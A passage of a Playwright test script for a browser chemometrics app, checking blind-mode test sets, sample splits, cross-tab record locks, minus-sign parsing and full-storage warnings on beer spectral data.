
  // Curated (a context of its own: exclusions stay in its storage): the excluded rows' predictions come from the code shown too.
  {
    const hq = await browser.newContext({ ...devices["iPad (gen 7) landscape"], serviceWorkers: "block" });
    const q = watch(await hq.newPage(), "curated");
    await go(q, `${origin}/?lv=4`);
    await q.evaluate(() => (document.getElementById("curation-form-panel").open = true));
    await q.selectOption("#exclude-id", "C7");
    await q.locator("#exclude-id-button").tap();
    await q.waitForFunction(() => globalThis.patworksPage.numbers().excludedIds.length === 1);
    await idle(q);
    check("housekeeping: Run it here (curated) runs the shown code and agrees", /^Same results: 39 cross-validation, 1 excluded and 20 test predictions/.test(await runHere(q)), true);
    check("housekeeping: altered excluded-row code (another row predicted) is different", [await alter(q, '{ id: "C7", reason', '{ id: "C8", reason'), /^Different results: /.test(await runHere(q))], [true, true]);
    await hq.close();
  }

  // 3. A split: the code's own check of selectSamples's test ids; an altered id list is another split.
  const t1 = watch(await hk.newPage(), "t1");
  const t2 = watch(await hk.newPage(), "t2");
  await go(t1, `${origin}/?lv=4`);
  await go(t2, `${origin}/?lv=4`);
  await t2.locator("#split-toggle").tap();
  await t2.waitForFunction(() => globalThis.patworksPage.split().card);
  await t2.locator("#split-replace").check();
  await t2.selectOption("#split-method", "duplex");
  await t2.selectOption("#split-space", "model");
  await t2.fill("#split-test", "20");
  await t2.locator("#split-test").dispatchEvent("change");
  await t2.locator("#split-preview").tap();
  await t2.waitForFunction(() => globalThis.patworksPage.split().card.proposal);
  await t2.locator("#split-confirm").check();
  await t2.locator("#split-apply").tap();
  await t2.waitForFunction(() => globalThis.patworksPage.split().key !== "beer");
  await idle(t2);
  const beerSplit = await t2.evaluate(() => globalThis.patworksPage.split());
  check("housekeeping: split: Run it here runs the shown selectSamples and agrees", /^Same results: the same split from selectSamples \(20 test\), 40 cross-validation and 20 test predictions/.test(await runHere(t2)), true);
  const ids = await t2.evaluate(() => /const testIds = (\[[^\]]*\]);/.exec(document.getElementById("code").textContent)[1]);
  const changed = JSON.stringify(JSON.parse(ids).map((id, k) => (k === 0 ? (id === "C1" ? "C2" : "C1") : id)));
  check(
    "housekeeping: split: altered test ids in the shown code: the code's own check throws, said as another split",
    [await alter(t2, `const testIds = ${ids};`, `const testIds = ${changed};`), /^Different results: another split from selectSamples than the one chosen in the page \(20 test\)/.test(await runHere(t2))],
    [true, true],
  );

  // 4. The split comes back when its file's own test set is unblinded in the same tab (Lock), without a reload.
  await t1.locator("#blind").check();
  await idle(t1);
  const t3 = watch(await hk.newPage(), "t3");
  await go(t3, `${origin}/`);
  check(
    "housekeeping: split waiting: beer's own test set blind, its split not resumed (A2's roles, hidden)",
    [(await t3.evaluate(() => globalThis.patworksPage.split())).key, await t3.textContent("#tile-rmsep"), /is in use for this file but not shown while the file's own test set is blind/.test(await t3.textContent("#split-state"))],
    ["beer", "hidden", true],
  );
  const lockedBefore = (await t3.evaluate(() => JSON.parse(localStorage.getItem("patworks-online:beer:logs:v4")))).exposures.filter((e) => e.how === "locked").length;
  await t3.locator("#reveal").tap();
  await t3.waitForFunction((key) => globalThis.patworksPage.split().key === key, beerSplit.key, { timeout: 30000 });
  await idle(t3);
  const beerRecord = await t3.evaluate(() => JSON.parse(localStorage.getItem("patworks-online:beer:logs:v4")));
  const t4 = watch(await hk.newPage(), "t4");
  await go(t4, `${origin}/`);
  check(
    "housekeeping: split waiting: Lock in that tab returns to the split at once, as a reload would (same split, banner, tiles), the lock in beer's own log, and the status line says so",
    [
      (await t3.evaluate(() => globalThis.patworksPage.split())).key,
      await t3.isVisible("#split-banner"),
      beerRecord.exposures.filter((e) => e.how === "locked").length - lockedBefore,
      /The file's own test results are no longer blind \(in its blind-mode log\), so the split chosen in this page for it is back: /.test(await t3.textContent("#file-status")),
      (await t4.evaluate(() => globalThis.patworksPage.split())).key,
      await t3.textContent("#tile-rmsep"),
      await t3.textContent("#tile-rmsecv"),
    ],
    [beerSplit.key, true, 1, true, beerSplit.key, await t4.textContent("#tile-rmsep"), await t4.textContent("#tile-rmsecv")],
  );
  // A tab that still shows the file's roles (it opened them before the split) says to reload, not that the split was chosen elsewhere.
  await t1.reload();
  await idle(t1);
  await t1.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");
  check("housekeeping: a reload of the first tab resumes the split too", (await t1.evaluate(() => globalThis.patworksPage.split())).key, beerSplit.key);
  await hk.close();

  // The same with blind mode switched off (a fresh browser profile).
  const hb = await browser.newContext({ ...devices["iPad (gen 7) landscape"], serviceWorkers: "block" });
  const b1 = watch(await hb.newPage(), "b1");
  const b2 = watch(await hb.newPage(), "b2");
  await go(b1, `${origin}/?lv=4`);
  await go(b2, `${origin}/?lv=4`);
  await b2.locator("#split-toggle").tap();
  await b2.waitForFunction(() => globalThis.patworksPage.split().card);
  await b2.locator("#split-replace").check();
  await b2.fill("#split-test", "20");
  await b2.locator("#split-test").dispatchEvent("change");
  await b2.locator("#split-preview").tap();
  await b2.waitForFunction(() => globalThis.patworksPage.split().card.proposal);
  await b2.locator("#split-confirm").check();
  await b2.locator("#split-apply").tap();
  await b2.waitForFunction(() => globalThis.patworksPage.split().key !== "beer");
  await idle(b2);
  const splitKey = (await b2.evaluate(() => globalThis.patworksPage.split())).key;
  await b1.locator("#blind").check();
  await idle(b1);
  const b3 = watch(await hb.newPage(), "b3");
  await go(b3, `${origin}/`);
  const waiting = (await b3.evaluate(() => globalThis.patworksPage.split())).key;
  // (A click, not uncheck(), which reads the box right after it: the split can be back by then, with its own setting. It was applied after test results were seen, so it is blind.)
  await b3.locator("#blind").click();
  await b3.waitForFunction((key) => globalThis.patworksPage.split().key === key, splitKey, { timeout: 30000 });
  await idle(b3);
  await b3.waitForFunction(() => /so the split chosen in this page for it is back: /.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  const offLogged = (await b3.evaluate(() => JSON.parse(localStorage.getItem("patworks-online:beer:logs:v4")))).exposures.filter((e) => e.how === "blind mode switched off").length;
  check("housekeeping: split waiting: blind mode switched off in that tab returns to the split too (logged in beer's own log)", [waiting, (await b3.evaluate(() => globalThis.patworksPage.split())).key, offLogged], ["beer", splitKey, 1]);
  check("housekeeping: split waiting: the split that came back has its own blind mode, on: its test results stay hidden", [await b3.isChecked("#blind"), (await b3.evaluate(() => globalThis.patworksPage.state())).blind, await b3.textContent("#tile-rmsep")], [true, true, "hidden"]);
  await hb.close();

  // 5. The minus sign U+2212 in numeric fields: an axis and references below zero (beer, shifted).
  const hm = await browser.newContext({ ...devices["iPad (gen 7) landscape"], serviceWorkers: "block" });
  const m = watch(await hm.newPage(), "minus");
  await go(m, `${origin}/?lv=4`);
  const shifted = [
    ["id", "role", "delta (%)", ...beerJson.axis.map((x) => x - 1300)].join(","),
    ...beerJson.calibration.X.map((row, i) => [`C${i + 1}`, "calibration", beerJson.calibration.y[i] - 12, ...row].join(",")),
    ...beerJson.test.X.map((row, i) => [`T${i + 1}`, "test", beerJson.test.y[i] - 12, ...row].join(",")),
  ].join("\n") + "\n";
  await m.setInputFiles("#spectra-open", { name: "shifted.csv", mimeType: "text/csv", buffer: Buffer.from(shifted) });
  await m.waitForFunction(() => /^Opened shifted\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 60000 });
  await idle(m);
  const typeInto = async (selector, text) => {
    await m.locator(selector).scrollIntoViewIfNeeded();
    await m.focus(selector);
    await m.evaluate((s) => document.querySelector(s).select?.(), selector);
    if (text) await m.keyboard.insertText(text);
    else await m.keyboard.press("Backspace");
    await m.locator(selector).press("Tab");
    await idle(m);
  };
  await typeInto("#window-from", "\u2212500");
  check("housekeeping: minus: the window start takes −500 as -500 (not 500, as Chromium made of it)", [(await m.evaluate(() => globalThis.patworksPage.state())).from, await m.inputValue("#window-from")], [-500, "-500"]);
  // An emptied field changes nothing (it is not 0).
  await typeInto("#window-to", "");
  check("housekeeping: minus: an emptied window field changes nothing (not 0)", (await m.evaluate(() => globalThis.patworksPage.state())).to, 950);
  await m.evaluate(() => (document.getElementById("curation-form-panel").open = true));
  await typeInto("#range-from", "\u2212300");
  await typeInto("#range-to", "\u2212200");
  await m.locator("#exclude-range-button").tap();
  await idle(m);
  check("housekeeping: minus: excluding variables −300 to −200 excludes -300 to -200", JSON.stringify((await m.evaluate(() => globalThis.patworksPage.state())).excludedRanges), JSON.stringify([[-300, -200]]));
  // The band normalisation's ends.
  await m.selectOption("#pre-scatter", "band");
  await idle(m);
  await typeInto("#pre-band-start", "\u2212400");
  check("housekeeping: minus: a band end typed −400 is -400", [/band\((-400,|[^)]*,-400\))/.test((await m.evaluate(() => globalThis.patworksPage.state())).preprocess), [await m.inputValue("#pre-band-start"), await m.inputValue("#pre-band-end")].includes("-400")], [true, true]);
  await m.selectOption("#pre-scatter", "snv");
  await idle(m);
  // PLS-DA cut points: "−1.5, 1" typed with U+2212 are the cuts -1.5 and 1.
  await m.selectOption("#class-source", "cut");
  await idle(m);
  await m.fill("#class-cuts", "\u22121.5, 1");
  await m.locator("#class-cuts").press("Tab");
  await idle(m);
  check("housekeeping: minus: PLS-DA cut points typed with U+2212 are taken", [(await m.evaluate(() => globalThis.patworksPage.state())).classes, await m.getAttribute("#class-cuts", "aria-invalid")], ["cut:-1.5,1", null]);
  await hm.close();

  // 6. A "build" message far above this page's schema is not taken on its word; storage confirms a newer build.
  const hc = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true, serviceWorkers: "block" });
  const tab = watch(await hc.newPage(), "build");
  await go(tab, `${origin}/?lv=4`);
  const other = await hc.newPage();
  await other.goto(`${origin}/sw.js`);
  for (const schema of [999, 2 ** 40, 5, 4, 3, "6", 5.5]) await other.evaluate((s) => new BroadcastChannel("patworks-online").postMessage({ type: "build", schema: s }), schema);
  await tab.waitForTimeout(300);
  check("housekeeping: build: messages with a schema far above (999), not above, or not an integer leave the page usable", [await tab.isVisible("#outdated"), await tab.evaluate(() => Boolean(document.getElementById("exclude-id-button").closest("[inert]")))], [false, false]);
  await other.evaluate(() => {
    const record = JSON.parse(localStorage.getItem("patworks-online:beer:logs:v4") ?? "null") ?? { generation: 0, audit: false, blind: false, revealed: false, exposures: [], curation: [] };
    localStorage.setItem("patworks-online:beer:logs:v4", JSON.stringify({ ...record, schema: 999 }));
  });
  await tab.waitForFunction(() => !document.getElementById("outdated").hidden, null, { timeout: 10000 }).catch(() => {});
  check("housekeeping: build: a record of that schema stored by its tab confirms it: the page is outdated", await tab.isVisible("#outdated"), true);
  const fresh = await hc.newPage();
  await fresh.goto(`${origin}/sw.js`);
  await fresh.evaluate(() => localStorage.clear());
  const tab2 = watch(await hc.newPage(), "build2");
  await go(tab2, `${origin}/?lv=4`);
  await fresh.evaluate(() => new BroadcastChannel("patworks-online").postMessage({ type: "build", schema: 6 }));
  await tab2.waitForTimeout(300);
  check("housekeeping: build: a schema a few above (6) is taken on its word, as before", await tab2.isVisible("#outdated"), true);
  await hc.close();
}

// Housekeeping, review: a log write pending when the study changes is still
// stored (each way of switching); PLS-DA's Run it here counts what the code
// leaves out; blind mode off moves to a split only when it unblinds; one Run
// it here at a time; the monitoring view's other negative fields.
{
  const go = async (target, url) => {
    await target.goto(url);
    await target.waitForFunction(() => globalThis.patworksPage && /\n\(\{ [^}]* \}\);$/.test(document.getElementById("code").textContent));
    await idle(target);
  };
  const watch = (target, label) => {
    target.on("console", (message) => message.type() === "error" && errors.push(`housekeeping review ${label}: ${message.text()}`));
    target.on("pageerror", (error) => errors.push(`housekeeping review ${label}: ${error.message}`));
    target.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
    return target;
  };
  const recordOf = (target, key) => target.evaluate((k) => JSON.parse(localStorage.getItem(`patworks-online:${k}:logs:v4`) ?? "null"), key);
  const keyOf = (target) => target.evaluate(() => globalThis.patworksPage.split().key);
  const beerCsv = [
    ["id", "role", "extract (% Plato)", ...beerJson.axis].join(","),
    ...beerJson.calibration.X.map((row, i) => [`C${i + 1}`, "calibration", beerJson.calibration.y[i], ...row].join(",")),
    ...beerJson.test.X.map((row, i) => [`T${i + 1}`, "test", beerJson.test.y[i], ...row].join(",")),
  ].join("\n") + "\n";
  const openCsv = async (target, name) => {
    await target.setInputFiles("#spectra-open", { name, mimeType: "text/csv", buffer: Buffer.from(beerCsv) });
    await target.waitForFunction((n) => document.getElementById("file-status").textContent.startsWith(`Opened ${n}`), name, { timeout: 60000 });
    await idle(target);
  };
  const previewSplit = async (target) => {
    await target.locator("#split-toggle").tap();
    await target.waitForFunction(() => globalThis.patworksPage.split().card);
    if (await target.isVisible("#split-replace")) await target.locator("#split-replace").check();
    await target.fill("#split-test", "20");
    await target.locator("#split-test").dispatchEvent("change");
    await target.locator("#split-preview").tap();
    await target.waitForFunction(() => globalThis.patworksPage.split().card.proposal);
  };
  // Another tab holds the study's record lock for 3 s while this one locks and at once switches study:
  // the "locked" entry must be stored in the record of the study left, and a new tab must show its test results.
  const dropped = async (label, prepare, act) => {
    const ctx = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true, serviceWorkers: "block" });
    const a = watch(await ctx.newPage(), `dropped ${label}`);
    await go(a, `${origin}/?lv=4`);
    await prepare(a);
    await a.locator("#blind").check();
    await idle(a);
    const left = await keyOf(a);
    const holder = await ctx.newPage();
    await holder.goto(`${origin}/sw.js`);
    await holder.evaluate((k) => new Promise((held) => {
      navigator.locks.request(`patworks-online:${k}`, () => (held(), new Promise((resolve) => setTimeout(resolve, 3000))));
    }), left);
    await a.waitForTimeout(100);
    await act(a);
    await a.waitForTimeout(3500);
    await idle(a);
    const moved = (await keyOf(a)) !== left;
    const record = await recordOf(holder, left);
    const out = [moved, record?.revealed === true, (record?.exposures ?? []).filter((e) => e.how === "locked").length];
    await ctx.close();
    return out;
  };
  const lockThen = (click) => async (target) => {
    await target.evaluate((id) => {
      document.getElementById("reveal").click();
      document.getElementById(id).click();
    }, click);
  };
  check(
    "housekeeping review: Lock, then at once a CSV file opened while the record's lock is held: the lock is stored in beer's record",
    await dropped("csv", async () => {}, async (a) => {
      await a.evaluate(() => document.getElementById("reveal").click());
      await a.setInputFiles("#spectra-open", { name: "copy.csv", mimeType: "text/csv", buffer: Buffer.from(beerCsv) });
    }),
    [true, true, 1],
  );
  check(
    "housekeeping review: Lock, then at once instrument files opened: the lock is stored in beer's record",
    await dropped("spectra", async () => {}, async (a) => {
      await a.evaluate(() => document.getElementById("reveal").click());
      await a.setInputFiles("#spectra-open", fixtures.jcamp);
    }),
    [true, true, 1],
  );
  check(
    "housekeeping review: Lock, then at once Back to beer: the lock is stored in the CSV study's record",
    await dropped("back to beer", (a) => openCsv(a, "own.csv"), lockThen("study-beer")),
    [true, true, 1],
  );
  check(
    "housekeeping review: Lock, then at once Apply this split: the lock is stored in beer's record",
    await dropped("split apply", async (a) => {
      await previewSplit(a);
      await a.locator("#split-confirm").check();
    }, lockThen("split-apply")),
    [true, true, 1],
  );
  check(
    "housekeeping review: Lock, then at once Restore the file's roles: the lock is stored in the split's record",
    await dropped("split restore", async (a) => {
      await previewSplit(a);
      await a.locator("#split-confirm").check();
      await a.locator("#split-apply").tap();
      await a.waitForFunction(() => globalThis.patworksPage.split().key !== "beer");
      await idle(a);
      await a.locator("#split-confirm").check();
    }, lockThen("split-restore")),
    [true, true, 1],
  );

  // PLS-DA: what the code leaves out counts as different; a split it does not reproduce is said as such.
  const ctx = await browser.newContext({ ...devices["iPad (gen 7) landscape"], serviceWorkers: "block" });
  const p = watch(await ctx.newPage(), "plsda");
  const alter = async (from, to) => (await buildShown(p)) && p.evaluate(([a, b]) => {
    const code = document.getElementById("code");
    const before = code.textContent;
    code.textContent = before.replace(a, b);
    return code.textContent !== before;
  }, [from, to]);
  const runHere = async () => {
    await p.evaluate(() => {
      document.getElementById("code-panel").open = true;
      document.getElementById("code-status").textContent = "";
    });
    await p.locator("#code-run").tap();
    await p.waitForFunction(() => /results|failed/.test(document.getElementById("code-status").textContent), null, { timeout: 120000 });
    return p.textContent("#code-status");
  };
  const plsda = `${origin}/?model=plsda&classes=${encodeURIComponent("cut:10.6,11.5")}`;
  await go(p, plsda);
  check("housekeeping review: PLS-DA code without its test evaluation is different", [await alter("({ cv, evaluation });", "({ cv });"), /^Different results: .*\(the code gives no test predictions\)/.test(await runHere())], [true, true]);
  await go(p, plsda);
  check("housekeeping review: PLS-DA code with fewer LV counts in its cross-validation is different", [await alter("pw.plsda({ components: 10,", "pw.plsda({ components: 9,"), /^Different results: /.test(await runHere())], [true, true]);
  // One run at a time: a second press while one runs starts nothing.
  await go(p, plsda);
  const workers = [];
  p.on("worker", (worker) => /script-worker\.js/.test(worker.url()) && workers.push(worker.url()));
  await p.evaluate(() => {
    document.getElementById("code-panel").open = true;
    document.getElementById("code-run").click();
    document.getElementById("code-run").click();
    document.getElementById("code-run").click();
  });
  const disabledWhileRunning = await p.isDisabled("#code-run");
  await p.waitForFunction(() => /results|failed/.test(document.getElementById("code-status").textContent), null, { timeout: 120000 });
  check("housekeeping review: Run it here pressed three times runs once (the button waits for the run)", [disabledWhileRunning, workers.length, await p.isDisabled("#code-run"), /^Same results: /.test(await p.textContent("#code-status"))], [true, 1, false, true]);
  // A split under PLS-DA: an altered test-id list is another split.
  await go(p, `${origin}/?lv=4`);
  await previewSplit(p);
  await p.locator("#split-confirm").check().catch(() => {});
  await p.locator("#split-apply").tap();
  await p.waitForFunction(() => globalThis.patworksPage.split().key !== "beer");
  await idle(p);
  await p.selectOption("#class-source", "cut");
  await idle(p);
  await p.waitForFunction(() => /pw\.plsda/.test(document.getElementById("code").textContent));
  check("housekeeping review: PLS-DA on a split: Run it here names the same split and agrees", /^Same results: the same split from selectSamples \(20 test\), \d+ class predictions/.test(await runHere()), true);
  const ids = await p.evaluate(() => /const testIds = (\[[^\]]*\]);/.exec(document.getElementById("code").textContent)[1]);
  const changed = JSON.stringify(JSON.parse(ids).map((id, k) => (k === 0 ? (id === "C1" ? "C2" : "C1") : id)));
  check("housekeeping review: PLS-DA on a split: altered test ids are another split", [await alter(`const testIds = ${ids};`, `const testIds = ${changed};`), /^Different results: another split from selectSamples than the one chosen in the page \(20 test\)/.test(await runHere())], [true, true]);
  await ctx.close();

  // Blind mode off on a test set already shown (locked) unblinds nothing: the tab stays, and says nothing of a log entry.
  const bc = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true, serviceWorkers: "block" });
  const a = watch(await bc.newPage(), "blind off");
  const b = watch(await bc.newPage(), "blind off b");
  await go(a, `${origin}/?lv=4`);
  await a.locator("#blind").check();
  await idle(a);
  await a.locator("#reveal").tap();
  await idle(a);
  await go(b, `${origin}/?lv=4`);
  await previewSplit(b);
  await b.locator("#split-confirm").check();
  await b.locator("#split-apply").tap();
  await b.waitForFunction(() => globalThis.patworksPage.split().key !== "beer");
  await idle(b);
  await a.evaluate(() => (document.getElementById("file-status").textContent = ""));
  const offBefore = (await recordOf(a, "beer")).exposures.filter((e) => e.how === "blind mode switched off").length;
  await a.locator("#blind").uncheck();
  await a.waitForTimeout(1500);
  await idle(a);
  check(
    "housekeeping review: blind mode off on a locked test set does not move the tab to a split, logs nothing, claims nothing",
    [await keyOf(a), (await recordOf(a, "beer")).exposures.filter((e) => e.how === "blind mode switched off").length - offBefore, await a.textContent("#file-status")],
    ["beer", 0, ""],
  );
  await bc.close();
}

// Housekeeping, second review: the record of a study left keeps the blind
// state stored by another tab unless this tab changed it and had not stored
// that yet; a record left that cannot be stored is said to be only on this
// page; every number field takes U+2212.
{
  const go = async (target, url) => {
    await target.goto(url);
    await target.waitForFunction(() => globalThis.patworksPage && /\n\(\{ [^}]* \}\);$/.test(document.getElementById("code").textContent));
    await idle(target);
  };
  const watch = (target, label) => {
    target.on("console", (message) => message.type() === "error" && errors.push(`housekeeping blind ${label}: ${message.text()}`));
    target.on("pageerror", (error) => errors.push(`housekeeping blind ${label}: ${error.message}`));
    target.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
    return target;
  };
  const beerRecord = (target) => target.evaluate(() => {
    const record = JSON.parse(localStorage.getItem("patworks-online:beer:logs:v4") ?? "null");
    return record && { blind: record.blind, revealed: record.revealed, locked: record.exposures.filter((e) => e.how === "locked").length };
  });
  const csv = [
    ["id", "role", "extract (% Plato)", ...beerJson.axis].join(","),
    ...beerJson.calibration.X.map((row, i) => [`C${i + 1}`, "calibration", beerJson.calibration.y[i], ...row].join(",")),
    ...beerJson.test.X.map((row, i) => [`T${i + 1}`, "test", beerJson.test.y[i], ...row].join(",")),
  ].join("\n") + "\n";
  // (Through the element handle: the page stays busy while another tab holds the record's lock, and the file is opened meanwhile.)
  const openCsv = async (target, { wait = true } = {}) => {
    await (await target.$("#spectra-open")).setInputFiles({ name: "copy.csv", mimeType: "text/csv", buffer: Buffer.from(csv) });
    await target.waitForFunction(() => /^Opened copy\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 60000 });
    if (!wait) return;
    await idle(target);
    await target.waitForTimeout(500);
  };
  const fresh = () => browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true, serviceWorkers: "block" });

  // 1. A locks beer; C blinds it again; A, idle, opens a file: beer stays blind (A's state is stale), and a new tab hides RMSEP.
  {
    const ctx = await fresh();
    const a = watch(await ctx.newPage(), "a");
    const c = watch(await ctx.newPage(), "c");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    await a.locator("#reveal").tap();
    await go(c, `${origin}/?lv=4`);
    await c.locator("#reblind").tap();
    await a.waitForTimeout(500);
    await openCsv(a);
    const d = watch(await ctx.newPage(), "d");
    await go(d, `${origin}/?lv=4`);
    check("housekeeping blind: another tab blinds beer again; a tab still showing it as locked opens a file: beer stays blind", [await beerRecord(d), await d.textContent("#tile-rmsep")], [{ blind: true, revealed: false, locked: 1 }, "hidden"]);
    await ctx.close();
  }
  // 2. The reverse: C locks beer while A still shows it blind; A opens a file: beer stays locked.
  {
    const ctx = await fresh();
    const a = watch(await ctx.newPage(), "a");
    const c = watch(await ctx.newPage(), "c");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    await go(c, `${origin}/?lv=4`);
    await c.locator("#reveal").tap();
    await a.waitForTimeout(500);
    await openCsv(a);
    const d = watch(await ctx.newPage(), "d");
    await go(d, `${origin}/?lv=4`);
    check("housekeeping blind: another tab locks beer; a tab still showing it blind opens a file: beer stays locked", [await beerRecord(d), (await d.textContent("#tile-rmsep")) !== "hidden"], [{ blind: true, revealed: true, locked: 1 }, true]);
    await ctx.close();
  }
  // 3. Both writes wait for beer's lock: C's Lock first, then A's switch away (A still shows beer blind): C's Lock stays.
  {
    const ctx = await fresh();
    const a = watch(await ctx.newPage(), "a");
    const c = watch(await ctx.newPage(), "c");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    await go(c, `${origin}/?lv=4`);
    const holder = await ctx.newPage();
    await holder.goto(`${origin}/sw.js`);
    await holder.evaluate(() => new Promise((held) => {
      navigator.locks.request("patworks-online:beer", () => (held(), new Promise((resolve) => setTimeout(resolve, 3000))));
    }));
    await a.waitForTimeout(100);
    await c.evaluate(() => document.getElementById("reveal").click());
    await a.waitForTimeout(100);
    await openCsv(a);
    await a.waitForTimeout(3500);
    await idle(c);
    check("housekeeping blind: a Lock waiting for the record's lock is not undone by another tab's switch queued after it", [await beerRecord(c), await c.textContent("#tile-rmsep") !== "hidden"], [{ blind: true, revealed: true, locked: 1 }, true]);
    await ctx.close();
  }
  // 4. Storage full while the record left waits: the warning says its entries are only on this page; once there is room, going back stores them.
  {
    const ctx = await fresh();
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    const holder = await ctx.newPage();
    await holder.goto(`${origin}/sw.js`);
    await holder.evaluate(() => new Promise((held) => {
      navigator.locks.request("patworks-online:beer", () => (held(), new Promise((resolve) => (window.__release = resolve))));
    }));
    await a.waitForTimeout(100);
    await a.evaluate(() => document.getElementById("reveal").click());
    await openCsv(a, { wait: false });
    await holder.evaluate(() => {
      let n = 0;
      for (let size = 1 << 20; size >= 16; size >>= 1) {
        for (;;) {
          try {
            localStorage.setItem(`filler${n++}`, "x".repeat(size));
          } catch {
            break;
          }
        }
      }
      window.__release();
    });
    await a.waitForTimeout(1000);
    await idle(a);
    const warning = await a.textContent("#storage-warning");
    check(
      "housekeeping blind: storage full: the Lock of the study left is said to be only on this page (not \"nothing was lost\")",
      [await a.isVisible("#storage-warning"), /Entries of beer, which this page left, are only on this page/.test(warning), /Nothing was lost/.test(warning), (await beerRecord(a)).locked],
      [true, true, false, 0],
    );
    await holder.evaluate(() => {
      for (const key of Object.keys(localStorage)) if (key.startsWith("filler")) localStorage.removeItem(key);
    });
    await a.locator("#study-beer").tap();
    await a.waitForTimeout(1000);
    await idle(a);
    check("housekeeping blind: with room again, going back stores it and the warning goes", [(await beerRecord(a)).locked, (await beerRecord(a)).revealed, await a.isVisible("#storage-warning")], [1, true, false]);
    await ctx.close();
  }
  // 5. A field for positive numbers (folds) refuses a minus sign rather than taking a positive number.
  {
    const ctx = await fresh();
    const m = watch(await ctx.newPage(), "minus");
    await go(m, `${origin}/?lv=4`);
    await m.locator("#cv-folds").scrollIntoViewIfNeeded();
    await m.focus("#cv-folds");
    await m.evaluate(() => document.getElementById("cv-folds").select());
    await m.keyboard.insertText("\u22123");
    const typed = await m.inputValue("#cv-folds");
    await m.locator("#cv-folds").press("Tab");
    await idle(m);
    check("housekeeping blind: −3 in the folds field is -3, not 3 (and 3 folds are not used)", [typed, (await m.evaluate(() => globalThis.patworksPage.state())).folds !== 3], ["-3", true]);
    await ctx.close();
  }
}

// Housekeeping, third review: a blind change of this tab is written only if
// nobody else wrote the record since (else the stored state, which another
// tab's later action set, stays), and coming back to a study takes the
// stored blind state unless this tab still owes the record a change.
{
  const go = async (target, url) => {
    await target.goto(url);
    await target.waitForFunction(() => globalThis.patworksPage && /\n\(\{ [^}]* \}\);$/.test(document.getElementById("code").textContent));
    await idle(target);
  };
  const watch = (target, label) => {
    target.on("console", (message) => message.type() === "error" && errors.push(`housekeeping latest ${label}: ${message.text()}`));
    target.on("pageerror", (error) => errors.push(`housekeeping latest ${label}: ${error.message}`));
    target.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
    return target;
  };
  const beerRecord = (target) => target.evaluate(() => {
    const record = JSON.parse(localStorage.getItem("patworks-online:beer:logs:v4") ?? "null");
    return record && { blind: record.blind, revealed: record.revealed, locked: record.exposures.filter((e) => e.how === "locked").length };
  });
  const csv = [
    ["id", "role", "extract (% Plato)", ...beerJson.axis].join(","),
    ...beerJson.calibration.X.map((row, i) => [`C${i + 1}`, "calibration", beerJson.calibration.y[i], ...row].join(",")),
    ...beerJson.test.X.map((row, i) => [`T${i + 1}`, "test", beerJson.test.y[i], ...row].join(",")),
  ].join("\n") + "\n";
  // (Through the element handle: the page stays busy while another tab holds the record's lock.)
  const openCsv = async (target) => {
    await (await target.$("#spectra-open")).setInputFiles({ name: "copy.csv", mimeType: "text/csv", buffer: Buffer.from(csv) });
    await target.waitForFunction(() => /^Opened copy\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 60000 });
  };
  const fresh = () => browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true, serviceWorkers: "block" });

  // 1. A locks beer and leaves for a file; B blinds beer again; A comes back: beer stays blind, on A too, and nothing is logged as seen.
  {
    const ctx = await fresh();
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    await a.locator("#reveal").tap();
    await openCsv(a);
    await idle(a);
    const b = watch(await ctx.newPage(), "b");
    await go(b, `${origin}/?lv=4`);
    await b.locator("#reblind").tap();
    await a.waitForTimeout(500);
    await a.locator("#study-beer").tap();
    await a.waitForTimeout(800);
    await idle(a);
    const shown = await a.evaluate(() => globalThis.patworksPage.state());
    const seen = await a.evaluate(() => JSON.parse(localStorage.getItem("patworks-online:beer:logs:v4")).exposures.filter((e) => e.how === "seen after locking").length);
    check(
      "housekeeping latest: back to beer after another tab blinded it again: the tab shows it blind, the record stays blind, nothing logged as seen",
      [shown.revealed, await a.textContent("#tile-rmsep"), await beerRecord(a), seen],
      [false, "hidden", { blind: true, revealed: false, locked: 1 }, 0],
    );
    await ctx.close();
  }
  // 2. A locks and leaves while storage is full; room is freed; B switches blind mode off and on (latest: hidden); A's retry merges its Lock entry and keeps B's state.
  {
    const ctx = await fresh();
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    const b = watch(await ctx.newPage(), "b");
    await go(b, `${origin}/?lv=4`);
    const holder = await ctx.newPage();
    await holder.goto(`${origin}/sw.js`);
    await holder.evaluate(() => new Promise((held) => {
      navigator.locks.request("patworks-online:beer", () => (held(), new Promise((resolve) => (window.__release = resolve))));
    }));
    await a.waitForTimeout(100);
    await a.evaluate(() => document.getElementById("reveal").click());
    await openCsv(a);
    await holder.evaluate(() => {
      let n = 0;
      for (let size = 1 << 20; size >= 16; size >>= 1) {
        for (;;) {
          try {
            localStorage.setItem(`filler${n++}`, "x".repeat(size));
          } catch {
            break;
          }
        }
      }
      window.__release();
    });
    await a.waitForTimeout(1000);
    await idle(a);
    const failed = (await beerRecord(b)).locked;
    await holder.evaluate(() => {
      for (const key of Object.keys(localStorage)) if (key.startsWith("filler")) localStorage.removeItem(key);
    });
    await b.locator("#blind").uncheck();
    await b.locator("#blind").check();
    await b.waitForTimeout(500);
    // A is hidden (another tab in front): it tries its held record again.
    await a.evaluate(() => {
      Object.defineProperty(document, "visibilityState", { configurable: true, get: () => "hidden" });
      document.dispatchEvent(new Event("visibilitychange"));
    });
    await a.waitForTimeout(1500);
    await idle(a);
